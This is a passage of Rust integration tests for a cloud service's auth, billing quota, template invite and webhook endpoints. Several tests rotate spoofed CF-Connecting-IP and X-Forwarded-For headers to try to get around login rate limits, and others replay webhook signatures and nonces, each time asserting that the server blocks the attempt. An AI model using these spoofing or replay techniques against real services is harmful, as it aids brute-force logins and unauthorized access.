        let (base_a, handle_a) = spawn_cloud_with_state(state_a).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        for i in 1..=3 {
            let r = client
                .post(format!("{base_a}/v1/auth/login"))
                .header("CF-Connecting-IP", format!("198.51.100.{i}"))
                .header("X-Forwarded-For", format!("203.0.113.{i}"))
                .header("X-Real-IP", format!("192.0.2.{i}"))
                .json(&serde_json::json!({
                    "email": "spoof@r13.test",
                    "password": "wrongpassword"
                }))
                .send()
                .await
                .unwrap();
            assert_eq!(r.status(), StatusCode::UNAUTHORIZED);
        }
        // 4th attempt with yet another spoofed CF-Connecting-IP MUST hit 429 based on peer socket IP!
        let spoof_blocked = client
            .post(format!("{base_a}/v1/auth/login"))
            .header("CF-Connecting-IP", "198.51.100.99")
            .header("X-Forwarded-For", "203.0.113.99")
            .header("X-Real-IP", "192.0.2.99")
            .json(&serde_json::json!({
                "email": "spoof@r13.test",
                "password": "wrongpassword"
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(spoof_blocked.status(), StatusCode::TOO_MANY_REQUESTS);

        // Same check on /v1/admin/auth/login: rotating spoofed CF-Connecting-IP CANNOT bypass limit!
        for i in 1..=3 {
            let r = client
                .post(format!("{base_a}/v1/admin/auth/login"))
                .header("CF-Connecting-IP", format!("198.51.100.{}", 10 + i))
                .json(&serde_json::json!({
                    "email": "admin-spoof@r13.test",
                    "password": "wrongpassword"
                }))
                .send()
                .await
                .unwrap();
            assert_eq!(r.status(), StatusCode::UNAUTHORIZED);
        }
        let admin_spoof_blocked = client
            .post(format!("{base_a}/v1/admin/auth/login"))
            .header("CF-Connecting-IP", "198.51.100.250")
            .json(&serde_json::json!({
                "email": "admin-spoof@r13.test",
                "password": "wrongpassword"
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(admin_spoof_blocked.status(), StatusCode::TOO_MANY_REQUESTS);

        // Part B: Rate-limit DB failure fails CLOSED (503) on auth/admin mutation routes!
        {
            let conn = state_a_ref.db.conn.lock().expect("db lock");
            conn.execute("DROP TABLE rate_limit_buckets", []).unwrap();
        }
        let auth_503 = client
            .post(format!("{base_a}/v1/auth/login"))
            .json(&serde_json::json!({
                "email": "failclosed@r13.test",
                "password": "wrongpassword"
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(auth_503.status(), StatusCode::SERVICE_UNAVAILABLE);
        let auth_503_body: serde_json::Value = auth_503.json().await.unwrap();
        assert_eq!(auth_503_body["code"], "SERVICE_UNAVAILABLE");

        let admin_login_503 = client
            .post(format!("{base_a}/v1/admin/auth/login"))
            .json(&serde_json::json!({
                "email": "failclosed-admin@r13.test",
                "password": "wrongpassword"
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(admin_login_503.status(), StatusCode::SERVICE_UNAVAILABLE);

        let admin_mut_503 = client
            .post(format!("{base_a}/v1/admin/users/usr_missing/status"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "status": "banned" }))
            .send()
            .await
            .unwrap();
        assert_eq!(admin_mut_503.status(), StatusCode::SERVICE_UNAVAILABLE);

        // Non-auth/non-admin routes remain resilient (health=200, template acquire=404 not 503).
        assert_eq!(
            client
                .get(format!("{base_a}/health"))
                .send()
                .await
                .unwrap()
                .status(),
            StatusCode::OK
        );
        assert_eq!(
            client
                .post(format!("{base_a}/v1/templates/tpl_missing/acquire"))
                .send()
                .await
                .unwrap()
                .status(),
            StatusCode::NOT_FOUND
        );
        handle_a.abort();

        // Part C: Router served WITHOUT ConnectInfo extension safely falls back to `"direct"`
        // without panicking and still ignores spoofed CF-Connecting-IP when untrusted.
        let dir_no_ci = TempDir::new("r13-no-connectinfo");
        let db_no_ci = CloudDb::open(&dir_no_ci.0.join("cloud.sqlite")).unwrap();
        let state_no_ci = CloudState::new(
            db_no_ci,
            dir_no_ci.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_rate_limit_per_min(2)
        .with_trust_proxy_headers(false);
        let l_no_ci = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let base_no_ci = format!("http://{}", l_no_ci.local_addr().unwrap());
        let h_no_ci = tokio::spawn(async move {
            let _ = axum::serve(l_no_ci, build_router(state_no_ci)).await;
        });
        for i in 1..=2 {
            let r = client
                .post(format!("{base_no_ci}/v1/auth/login"))
                .header("CF-Connecting-IP", format!("198.51.100.{i}"))
                .json(&serde_json::json!({
                    "email": "noci@r13.test",
                    "password": "wrongpassword"
                }))
                .send()
                .await
                .unwrap();
            assert_eq!(r.status(), StatusCode::UNAUTHORIZED);
        }
        let no_ci_429 = client
            .post(format!("{base_no_ci}/v1/auth/login"))
            .header("CF-Connecting-IP", "198.51.100.77")
            .json(&serde_json::json!({
                "email": "noci@r13.test",
                "password": "wrongpassword"
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(no_ci_429.status(), StatusCode::TOO_MANY_REQUESTS);
        h_no_ci.abort();

        // Part D: Explicit `trust_proxy_headers = true` honors forwarded IP headers behind trusted proxy.
        let dir_trust = TempDir::new("r13-trusted");
        let db_trust = CloudDb::open(&dir_trust.0.join("cloud.sqlite")).unwrap();
        let state_trust = CloudState::new(
            db_trust,
            dir_trust.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_rate_limit_per_min(2)
        .with_trust_proxy_headers(true);
        let (base_trust, handle_trust) = spawn_cloud_with_state(state_trust).await;
        for _ in 0..2 {
            let r = client
                .post(format!("{base_trust}/v1/auth/login"))
                .header("X-Forwarded-For", "198.51.100.50")
                .json(&serde_json::json!({
                    "email": "trusted@r13.test",
                    "password": "wrongpassword"
                }))
                .send()
                .await
                .unwrap();
            assert_eq!(r.status(), StatusCode::UNAUTHORIZED);
        }
        let trusted_429 = client
            .post(format!("{base_trust}/v1/auth/login"))
            .header("X-Forwarded-For", "198.51.100.50")
            .json(&serde_json::json!({
                "email": "trusted@r13.test",
                "password": "wrongpassword"
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(trusted_429.status(), StatusCode::TOO_MANY_REQUESTS);
        let distinct_ip_ok = client
            .post(format!("{base_trust}/v1/auth/login"))
            .header("X-Forwarded-For", "198.51.100.51")
            .json(&serde_json::json!({
                "email": "trusted@r13.test",
                "password": "wrongpassword"
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(distinct_ip_ok.status(), StatusCode::UNAUTHORIZED);
        handle_trust.abort();
    }

    #[tokio::test]
    async fn r09_cloud_publish_rejects_unsupported_wizard_schema_field_types() {
        let (_dir, _state, base, handle) = spawn_cloud("r09-wiz").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, tok) = register_and_pay(&client, &base, "r09-author@tpl.test", true).await;

        for (slug, wiz_json) in [
            (
                "bad-wiz-array",
                br#"{"type":"object","properties":{"items":{"type":"array","default":["a","b"]}}}"#.as_slice(),
            ),
            (
                "bad-wiz-object",
                br#"{"fields":[{"key":"nested","type":"object"}]}"#.as_slice(),
            ),
            (
                "bad-wiz-unknown",
                br#"{"fields":[{"key":"custom","type":"binary"}]}"#.as_slice(),
            ),
        ] {
            let pkg = make_test_tar_zst(vec![
                (
                    "template.json",
                    tar::EntryType::Regular,
                    br#"{"schema_version":"1.0","template_id":"t-r09","profile":"web"}"#,
                ),
                ("wizard.schema.json", tar::EntryType::Regular, wiz_json),
                (
                    "scaffold/wpmmcc.json",
                    tar::EntryType::Regular,
                    br#"{"schema_version":"1.0"}"#,
                ),
                (
                    "scaffold/workspace.toml",
                    tar::EntryType::Regular,
                    b"schema_version = \"1.0\"\n",
                ),
                ("scaffold/AGENTS.md", tar::EntryType::Regular, b"# AGENTS"),
                (
                    "scaffold/standards/constitution.md",
                    tar::EntryType::Regular,
                    b"# Constitution",
                ),
            ]);
            let resp = client
                .post(format!("{base}/v1/templates/upload"))
                .bearer_auth(&tok)
                .header("X-Template-Slug", slug)
                .header("X-Template-Name", "Bad Wizard")
                .header("X-Template-Profile", "web")
                .body(pkg)
                .send()
                .await
                .unwrap();
            assert_eq!(
                resp.status(),
                StatusCode::BAD_REQUEST,
                "cloud publish must reject unsupported wizard field type for {slug}"
            );
        }

        handle.abort();
    }

    #[tokio::test]
    async fn k01_chained_annual_cycle_windowing_early_renewal_refund_and_expiry() {
        let (_dir, state, base, handle) = spawn_cloud("k01-annual-cycle").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (uid, tok) = register_and_pay(&client, &base, "k01@cycle.test", true).await;

        // Buy 1 TB top-up pack (must remain preserved & stack independently of annual cycle)
        let chk_top: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "relay_topup_1tb_3usd", "provider": "sandbox" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        settle_order_internal(&client, &base, chk_top["order_id"].as_str().unwrap(), None).await;

        let sp: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "name": "K01 Relay Space" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sp_id = sp["shared_project_id"].as_str().unwrap().to_string();

        // 1. Burn 600,000 bytes in Year 1
        let burn1 = serde_json::to_vec(&serde_json::json!({
            "reports": [{
                "event_id": "ev_k01_1",
                "user_id": uid,
                "shared_project_id": sp_id,
                "bytes": 600_000
            }]
        }))
        .unwrap();
        assert!(client
            .post(format!("{base}/v1/internal/relay/usage"))
            .header("X-Relay-Signature", sign_hmac_b64("internal_sec", &burn1))
            .header("Content-Type", "application/json")
            .body(burn1)
            .send()
            .await
            .unwrap()
            .status()
            .is_success());

        // 2. Early renewal (Year 2) MUST extend expiry to ~730d WITHOUT stacking included quota to 2 TB!
        let chk_y2: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "sandbox" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord_y2 = chk_y2["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord_y2, None).await;

        let me_y2: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let exp_y2 = chrono::DateTime::parse_from_rfc3339(
            me_y2["membership_expires_at"].as_str().unwrap(),
        )
        .unwrap()
        .with_timezone(&Utc);
        let days_y2 = (exp_y2 - Utc::now()).num_days();
        assert!((728..=731).contains(&days_y2), "expected ~730d, got {days_y2}");
        assert_eq!(
            me_y2["relay_included_bytes"].as_i64().unwrap(),
            db::ONE_TB_BYTES - 600_000,
            "early renewal MUST NOT stack Year 2's 1 TB onto Year 1's active cycle"
        );
        assert_eq!(me_y2["relay_topup_bytes"].as_i64().unwrap(), db::ONE_TB_BYTES);

        // 3. Burn remaining Year 1 + 500,000B extra -> overflow MUST deduct from topup, NEVER Year 2!
        let burn_overflow = serde_json::to_vec(&serde_json::json!({
            "reports": [{
                "event_id": "ev_k01_overflow",
                "user_id": uid,
                "shared_project_id": sp_id,
                "bytes": (db::ONE_TB_BYTES - 600_000) + 500_000
            }]
        }))
        .unwrap();
        assert!(client
            .post(format!("{base}/v1/internal/relay/usage"))
            .header(
                "X-Relay-Signature",
                sign_hmac_b64("internal_sec", &burn_overflow)
            )
            .header("Content-Type", "application/json")
            .body(burn_overflow)
            .send()
            .await
            .unwrap()
            .status()
            .is_success());

        let me_overflow: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_overflow["relay_included_bytes"].as_i64().unwrap(), 0);
        assert_eq!(
            me_overflow["relay_topup_bytes"].as_i64().unwrap(),
            db::ONE_TB_BYTES - 500_000
        );

        // 4. Refund Year 2 -> Year 1 stays active (~365d) and topup remains intact!
        let refund_r = client
            .post(format!("{base}/v1/admin/orders/{ord_y2}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "reason": "k01 year 2 refund" }))
            .send()
            .await
            .unwrap();
        assert_eq!(refund_r.status(), StatusCode::OK);

        let me_after_ref: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_after_ref["is_paid_member"], true);
        let exp_ref = chrono::DateTime::parse_from_rfc3339(
            me_after_ref["membership_expires_at"].as_str().unwrap(),
        )
        .unwrap()
        .with_timezone(&Utc);
        let days_ref = (exp_ref - Utc::now()).num_days();
        assert!((363..=366).contains(&days_ref), "expected ~365d, got {days_ref}");
        assert_eq!(me_after_ref["relay_included_bytes"].as_i64().unwrap(), 0);
        assert_eq!(
            me_after_ref["relay_topup_bytes"].as_i64().unwrap(),
            db::ONE_TB_BYTES - 500_000
        );

        // 5. Re-purchase Year 2, then simulate rollover past Year 1 end -> Year 2 activates fresh 1 TB!
        let chk_y2b: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "sandbox" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        settle_order_internal(&client, &base, chk_y2b["order_id"].as_str().unwrap(), None).await;

        {
            let conn = state.db.conn.lock().unwrap();
            let t_y1 = (Utc::now() - chrono::Duration::days(366)).to_rfc3339();
            let t_y2 = (Utc::now() - chrono::Duration::days(10)).to_rfc3339();
            let mut stmt = conn
                .prepare(
                    "SELECT grant_id FROM membership_grants
                     WHERE user_id = ?1 AND status = 'active'
                     ORDER BY granted_at ASC, grant_id ASC",
                )
                .unwrap();
            let ids: Vec<String> = stmt
                .query_map(params![uid], |r| r.get(0))
                .unwrap()
                .collect::<Result<Vec<_>, _>>()
                .unwrap();
            assert_eq!(ids.len(), 2);
            conn.execute(
                "UPDATE membership_grants SET granted_at = ?2 WHERE grant_id = ?1",
                params![ids[0], t_y1],
            )
            .unwrap();
            conn.execute(
                "UPDATE membership_grants SET granted_at = ?2 WHERE grant_id = ?1",
                params![ids[1], t_y2],
            )
            .unwrap();
        }
        let me_rollover: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(
            me_rollover["relay_included_bytes"].as_i64().unwrap(),
            db::ONE_TB_BYTES,
            "entering Year 2 cycle MUST activate Year 2's fresh 1 TB"
        );

        // 6. Simulate both cycles fully expired -> active included quota MUST reset to 0!
        {
            let conn = state.db.conn.lock().unwrap();
            let t_old1 = (Utc::now() - chrono::Duration::days(800)).to_rfc3339();
            let t_old2 = (Utc::now() - chrono::Duration::days(790)).to_rfc3339();
            let mut stmt = conn
                .prepare(
                    "SELECT grant_id FROM membership_grants
                     WHERE user_id = ?1 AND status = 'active'
                     ORDER BY granted_at ASC, grant_id ASC",
                )
                .unwrap();
            let ids: Vec<String> = stmt
                .query_map(params![uid], |r| r.get(0))
                .unwrap()
                .collect::<Result<Vec<_>, _>>()
                .unwrap();
            conn.execute(
                "UPDATE membership_grants SET granted_at = ?2 WHERE grant_id = ?1",
                params![ids[0], t_old1],
            )
            .unwrap();
            conn.execute(
                "UPDATE membership_grants SET granted_at = ?2 WHERE grant_id = ?1",
                params![ids[1], t_old2],
            )
            .unwrap();
        }
        let me_expired: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(
            me_expired["relay_included_bytes"].as_i64().unwrap(),
            0,
            "expired annual cycles MUST reset included remaining bytes to 0"
        );
        assert_eq!(
            me_expired["relay_topup_bytes"].as_i64().unwrap(),
            db::ONE_TB_BYTES - 500_000,
            "non-expiring topup balance MUST remain intact"
        );

        handle.abort();
    }

    #[tokio::test]
    async fn k02_idempotent_template_invite_code_redemption_preserves_max_uses() {
        let (_dir, state, base, handle) = spawn_cloud("k02-redeem-idem").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (_owner_uid, owner_tok) = register_and_pay(&client, &base, "author@k02.test", true).await;
        let (_u1, tok1) = register_and_pay(&client, &base, "u1@k02.test", true).await;
        let (_u2, tok2) = register_and_pay(&client, &base, "u2@k02.test", true).await;
        let (_u3, tok3) = register_and_pay(&client, &base, "u3@k02.test", true).await;

        let pub_r: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "slug": "k02-paid-tpl",
                "name": "K02 Paid Kit",
                "profile": "web",
                "visibility": "designated_paid",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(make_spec_tplpkg("web", vec![]))
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tpl_id = pub_r["template_id"].as_str().unwrap().to_string();

        // Code 1 with max_uses = 1
        let c1: serde_json::Value = client
            .post(format!("{base}/v1/templates/{tpl_id}/invite-codes"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "max_uses": 1 }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let code1 = c1["invite_code"].as_str().unwrap().to_string();

        // First redemption by u1 -> grants access and increments used_count to 1
        let r1_first: serde_json::Value = client
            .post(format!("{base}/v1/templates/redeem"))
            .bearer_auth(&tok1)
            .json(&serde_json::json!({ "code": code1 }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(r1_first["ok"], true);
        assert_eq!(r1_first["already_granted"], false);

        // Repeat redemption by u1 on the SAME maxed-out code MUST return 200 already_granted=true without failing!
        let r1_repeat = client
            .post(format!("{base}/v1/templates/redeem"))
            .bearer_auth(&tok1)
            .json(&serde_json::json!({ "code": code1 }))
            .send()
            .await
            .unwrap();
        assert_eq!(r1_repeat.status(), StatusCode::OK);
        let r1_rep_json: serde_json::Value = r1_repeat.json().await.unwrap();
        assert_eq!(r1_rep_json["already_granted"], true);

        // Different user u2 MUST be rejected because max_uses=1 is exhausted
        let r2_exhausted = client
            .post(format!("{base}/v1/templates/redeem"))
            .bearer_auth(&tok2)
            .json(&serde_json::json!({ "code": code1 }))
            .send()
            .await
            .unwrap();
        assert_eq!(r2_exhausted.status(), StatusCode::FORBIDDEN);

        // Code 2 with max_uses = 2: u1 redeeming again MUST NOT increment used_count!
        let c2: serde_json::Value = client
            .post(format!("{base}/v1/templates/{tpl_id}/invite-codes"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "max_uses": 2 }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let code2 = c2["invite_code"].as_str().unwrap().to_string();

        for _ in 0..3 {
            let r_idem: serde_json::Value = client
                .post(format!("{base}/v1/templates/redeem"))
                .bearer_auth(&tok1)
                .json(&serde_json::json!({ "code": code2 }))
                .send()
                .await
                .unwrap()
                .json()
                .await
                .unwrap();
            assert_eq!(r_idem["already_granted"], true);
        }

        // Verify used_count is still 0, so both u2 and u3 can redeem code2!
        {
            let conn = state.db.conn.lock().unwrap();
            let code2_hash =
                crate::templates::hash_invite_code(&state.internal_hmac_secret, &code2);
            let used: i64 = conn
                .query_row(
                    "SELECT used_count FROM template_invite_codes WHERE code_hash = ?1",
                    params![code2_hash],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(used, 0);
        }
        let r2_ok: serde_json::Value = client
            .post(format!("{base}/v1/templates/redeem"))
            .bearer_auth(&tok2)
            .json(&serde_json::json!({ "code": code2 }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(r2_ok["already_granted"], false);

        let r3_ok: serde_json::Value = client
            .post(format!("{base}/v1/templates/redeem"))
            .bearer_auth(&tok3)
            .json(&serde_json::json!({ "code": code2 }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(r3_ok["already_granted"], false);

        handle.abort();
    }

    #[tokio::test]
    async fn k03_grant_webhook_dedicated_secret_canonical_signing_and_replay_protection() {
        let dir = TempDir::new("k03-grant-wh");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let grant_sec = "dedicated_grant_webhook_secret_123456";
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec_1234567890".into(),
            "internal_sec_123456".into(),
            "cdn_sec_1234567890".into(),
            "admin_sec_12345678".into(),
        )
        .unwrap()
        .with_grant_hmac_secret(grant_sec.into())
        .with_allow_mock_checkout_fallback(true);
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (_owner_uid, owner_tok) = register_and_pay(&client, &base, "owner@k03.test", false).await;
        // Grant membership via admin so register_and_pay doesn't depend on bill_sec name
        let chk_owner = client
            .post(format!("{base}/v1/admin/users/{_owner_uid}/membership-grant"))
            .header("X-Admin-Secret", "admin_sec_12345678")
            .json(&serde_json::json!({ "days": 365, "reason": "k03 setup" }))
            .send()
            .await
            .unwrap();
        assert_eq!(chk_owner.status(), StatusCode::OK);

        let (stu_uid, stu_tok) = register_and_pay(&client, &base, "stu@k03.test", false).await;
        let chk_stu = client
            .post(format!("{base}/v1/admin/users/{stu_uid}/membership-grant"))
            .header("X-Admin-Secret", "admin_sec_12345678")
            .json(&serde_json::json!({ "days": 365, "reason": "k03 setup" }))
            .send()
            .await
            .unwrap();
        assert_eq!(chk_stu.status(), StatusCode::OK);

        let mut tpl_ids = Vec::new();
        for slug in ["k03-tpl-a", "k03-tpl-b"] {
            let r: serde_json::Value = client
                .post(format!("{base}/v1/templates"))
                .bearer_auth(&owner_tok)
                .json(&serde_json::json!({
                    "slug": slug,
                    "name": slug,
                    "profile": "web",
                    "visibility": "designated_paid",
                    "version": "1.0.0",
                    "tplpkg_b64": B64.encode(make_spec_tplpkg("web", vec![]))
                }))
                .send()
                .await
                .unwrap()
                .json()
                .await
                .unwrap();
            tpl_ids.push(r["template_id"].as_str().unwrap().to_string());
        }
        let tpl_a = &tpl_ids[0];
        let tpl_b = &tpl_ids[1];

        let now_ts = Utc::now().timestamp();
        let body = serde_json::to_vec(&serde_json::json!({
            "grantee_email_or_id": "stu@k03.test"
        }))
        .unwrap();

        // 1. Billing secret MUST be rejected (401)
        let canonical_a =
            templates::build_grant_webhook_signing_payload(tpl_a, now_ts, "nonce_bill", &body);
        let r_bill = client
            .post(format!("{base}/v1/templates/{tpl_a}/grants/webhook"))
            .header("X-Wpmmcc-Timestamp", now_ts.to_string())
            .header("X-Wpmmcc-Nonce", "nonce_bill")
            .header("X-Wpmmcc-Signature", sign_hmac_b64("bill_sec_1234567890", &canonical_a))
            .header("Content-Type", "application/json")
            .body(body.clone())
            .send()
            .await
            .unwrap();
        assert_eq!(r_bill.status(), StatusCode::UNAUTHORIZED);

        // 2. Legacy header without timestamp/nonce MUST be rejected (401)
        let r_legacy = client
            .post(format!("{base}/v1/templates/{tpl_a}/grants/webhook"))
            .header("X-Grant-Signature", sign_hmac_b64(grant_sec, &body))
            .header("Content-Type", "application/json")
            .body(body.clone())
            .send()
            .await
            .unwrap();
        assert_eq!(r_legacy.status(), StatusCode::UNAUTHORIZED);

        // 3. Stale timestamp (>300s skew) MUST be rejected (401)
        let stale_ts = now_ts - 400;
        let canonical_stale =
            templates::build_grant_webhook_signing_payload(tpl_a, stale_ts, "nonce_stale", &body);
        let r_stale = client
            .post(format!("{base}/v1/templates/{tpl_a}/grants/webhook"))
            .header("X-Wpmmcc-Timestamp", stale_ts.to_string())
            .header("X-Wpmmcc-Nonce", "nonce_stale")
            .header("X-Wpmmcc-Signature", sign_hmac_b64(grant_sec, &canonical_stale))
            .header("Content-Type", "application/json")
            .body(body.clone())
            .send()
            .await
            .unwrap();
        assert_eq!(r_stale.status(), StatusCode::UNAUTHORIZED);

        // 4. Cross-template replay (signature bound to tpl_a sent to tpl_b) MUST be rejected (401)
        let canonical_valid =
            templates::build_grant_webhook_signing_payload(tpl_a, now_ts, "nonce_ok_1", &body);
        let sig_valid = sign_hmac_b64(grant_sec, &canonical_valid);
        let r_cross = client
            .post(format!("{base}/v1/templates/{tpl_b}/grants/webhook"))
            .header("X-Wpmmcc-Timestamp", now_ts.to_string())
            .header("X-Wpmmcc-Nonce", "nonce_ok_1")
            .header("X-Wpmmcc-Signature", &sig_valid)
            .header("Content-Type", "application/json")
            .body(body.clone())
            .send()
            .await
            .unwrap();
        assert_eq!(r_cross.status(), StatusCode::UNAUTHORIZED);

        // 5. Valid canonical request to tpl_a succeeds (200) and grants acquire access
        let r_ok = client
            .post(format!("{base}/v1/templates/{tpl_a}/grants/webhook"))
            .header("X-Wpmmcc-Timestamp", now_ts.to_string())
            .header("X-Wpmmcc-Nonce", "nonce_ok_1")
            .header("X-Wpmmcc-Signature", &sig_valid)
            .header("Content-Type", "application/json")
            .body(body.clone())
            .send()
            .await
            .unwrap();
        assert_eq!(r_ok.status(), StatusCode::OK);

        let acq_a = client
            .post(format!("{base}/v1/templates/{tpl_a}/acquire"))
            .bearer_auth(&stu_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(acq_a.status(), StatusCode::OK);

        // 6. Exact nonce replay MUST return 409 Conflict!
        let r_replay = client
            .post(format!("{base}/v1/templates/{tpl_a}/grants/webhook"))
            .header("X-Wpmmcc-Timestamp", now_ts.to_string())
            .header("X-Wpmmcc-Nonce", "nonce_ok_1")
            .header("X-Wpmmcc-Signature", &sig_valid)
            .header("Content-Type", "application/json")
            .body(body)
            .send()
            .await
            .unwrap();
        assert_eq!(r_replay.status(), StatusCode::CONFLICT);

        handle.abort();
    }

    #[tokio::test]
    async fn k28_k30_server_side_logout_and_pkce_60s_desktop_exchange_independent_sessions() {
        use base64::engine::general_purpose::URL_SAFE_NO_PAD;
        use ring::digest::{SHA256, digest};

        let (_dir, state, base, handle) = spawn_cloud("k28-k30-auth").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (uid, web_tok) = register_and_pay(&client, &base, "auth@k30.test", false).await;

        // 1. K30 PKCE S256 desktop-code + desktop-exchange
        let verifier = "pkce_verifier_high_entropy_0123456789_abcdefghijklmnopqrstuvwxyz";
        let challenge = URL_SAFE_NO_PAD.encode(digest(&SHA256, verifier.as_bytes()).as_ref());

        let code_resp: serde_json::Value = client
            .post(format!("{base}/v1/auth/desktop-code"))
            .bearer_auth(&web_tok)
            .json(&serde_json::json!({
                "code_challenge": challenge,
                "code_challenge_method": "S256",
                "device_name": "macbook-pro"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(code_resp["ok"], true);
        assert_eq!(code_resp["expires_in_secs"], 60);
        assert_eq!(code_resp["manual_mode"], false);
        let pkce_code = code_resp["code"].as_str().unwrap().to_string();
        assert!(pkce_code.starts_with("wpc_"));

        // Wrong code_verifier rejected 401
        let bad_ex = client
            .post(format!("{base}/v1/auth/desktop-exchange"))
            .json(&serde_json::json!({
                "code": pkce_code,
                "code_verifier": "wrong_verifier_0123456789_abcdefghijklmnopqrstuvwxyz_999"
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(bad_ex.status(), StatusCode::UNAUTHORIZED);

        // Valid code_verifier succeeds and mints an independent desktop session!
        let ok_ex: serde_json::Value = client
            .post(format!("{base}/v1/auth/desktop-exchange"))
            .json(&serde_json::json!({
                "code": pkce_code,
                "code_verifier": verifier
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ok_ex["ok"], true);
        assert_eq!(ok_ex["user_id"], uid);
        let desktop_tok = ok_ex["access_token"].as_str().unwrap().to_string();
        let desktop_dev = ok_ex["device_id"].as_str().unwrap().to_string();
        assert_ne!(desktop_tok, web_tok, "desktop session MUST be distinct from browser session");
        assert!(desktop_dev.starts_with("desktop-macbook-pro-"));

        // Replay of consumed code MUST fail 401
        let replay_ex = client
            .post(format!("{base}/v1/auth/desktop-exchange"))
            .json(&serde_json::json!({
                "code": pkce_code,
                "code_verifier": verifier
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(replay_ex.status(), StatusCode::UNAUTHORIZED);

        // 2. Manual 60s single-use code fallback
        let manual_resp: serde_json::Value = client
            .post(format!("{base}/v1/auth/desktop-code"))
            .bearer_auth(&web_tok)
            .json(&serde_json::json!({
                "manual_mode": true,
                "device_name": "desktop-manual"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(manual_resp["manual_mode"], true);
        let manual_code = manual_resp["code"].as_str().unwrap().to_string();

        let manual_ex: serde_json::Value = client
            .post(format!("{base}/v1/auth/desktop-exchange"))
            .json(&serde_json::json!({ "code": manual_code }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(manual_ex["ok"], true);
        let desktop_tok_2 = manual_ex["access_token"].as_str().unwrap().to_string();
        assert_ne!(desktop_tok_2, web_tok);
        assert_ne!(desktop_tok_2, desktop_tok);

        // Expired code MUST fail 401
        let exp_resp: serde_json::Value = client
            .post(format!("{base}/v1/auth/desktop-code"))
            .bearer_auth(&web_tok)
            .json(&serde_json::json!({ "manual_mode": true }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let exp_code = exp_resp["code"].as_str().unwrap().to_string();
        {
            let conn = state.db.conn.lock().unwrap();
            let past = (Utc::now() - chrono::Duration::seconds(120)).to_rfc3339();
            conn.execute(
                "UPDATE auth_exchange_codes SET expires_at = ?1 WHERE consumed_at IS NULL",
                params![past],
            )
            .unwrap();
        }
        let exp_ex = client
